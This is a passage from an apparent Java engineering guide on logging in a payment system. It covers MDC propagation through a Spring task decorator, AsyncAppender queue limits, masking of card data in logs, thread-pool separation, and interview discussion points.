// FIXED - ThreadPoolTaskExecutor configured with a TaskDecorator (§6) makes the
// capture/restore automatic for every task, with no per-call-site boilerplate
@Bean
ThreadPoolTaskExecutor reconciliationExecutor() {
    ThreadPoolTaskExecutor executor = new ThreadPoolTaskExecutor();
    executor.setCorePoolSize(16);
    executor.setTaskDecorator(new MdcTaskDecorator());   // from §6
    executor.initialize();
    return executor;
}
```

### Common Pitfalls in This Design

**Async queue saturation during a real incident.** During a card-network outage, retries flooded the Payment API's `AsyncAppender` queue past its `discardingThreshold`; INFO-level breadcrumbs needed to reconstruct the failure sequence were dropped by design, leaving only bare ERROR lines and materially slowing the incident response. **Fix**: alert on appender queue depth via Micrometer/JMX as an independent signal, and size the queue against peak, not average, load.

**PCI scope creep from an unmasked field added "temporarily."** A developer added a debug log of the raw settlement request (including the full PAN) to chase a one-off bug, then forgot to remove it — the log line survived three days in production before a log-content audit caught it. **Fix**: a CI check that fails the build if a log statement references a field named `pan`, `cvv`, `cardNumber`, or similar without going through `LogSafe`.

**Mixing the batch job's thread pool with the request-handling pool.** An early version reused the API's general-purpose executor for reconciliation, so a slow reconciliation night starved API request handling of threads. **Fix**: dedicated, separately-sized and separately-monitored pools per workload — see [Concurrency](../concurrency/concurrency.md) for pool-sizing fundamentals.

### Interview Discussion Points

**Why does the reconciliation job need its own `TaskDecorator` if the Payment API doesn't?** The API's MDC context (`requestId`) is set per-request by a servlet filter and naturally scoped to one HTTP thread; the batch job explicitly fans work out across a 16-thread pool, which is exactly the scenario where MDC's thread-local storage stops following the logical unit of work without a decorator.

**Why JSON logs here instead of a pattern layout?** Kibana needs to filter and aggregate by `reconciliationBatchId` and `orderId` across millions of lines per night — a task that is fast with indexed JSON fields and prohibitively slow with regex-parsed plaintext.

**Why cap the `AsyncAppender` queue instead of making it unbounded?** An unbounded queue would convert a slow downstream (disk, network) into unbounded heap growth on the JVM instead of the load-shedding or back-pressure behavior an operator can actually see and react to — see [Performance & Tuning](../performance_and_tuning/performance_and_tuning.md) for the general principle of bounding queues to make overload visible rather than silently absorbing it.

---

## Related / See Also

- [Concurrency](../concurrency/concurrency.md) — thread pools, `ExecutorService` internals, and why pooled threads are long-lived and reused (the root cause of MDC leakage across tasks)
- [Structured Concurrency & Loom](../structured_concurrency_and_loom/structured_concurrency_and_loom.md) — virtual threads, `ScopedValue`, and `StructuredTaskScope` as the modern, structured replacement for manual MDC propagation
- [Performance & Tuning](../performance_and_tuning/performance_and_tuning.md) — JMH benchmarking discipline and JVM tuning that applies equally to measuring logging overhead in hot paths
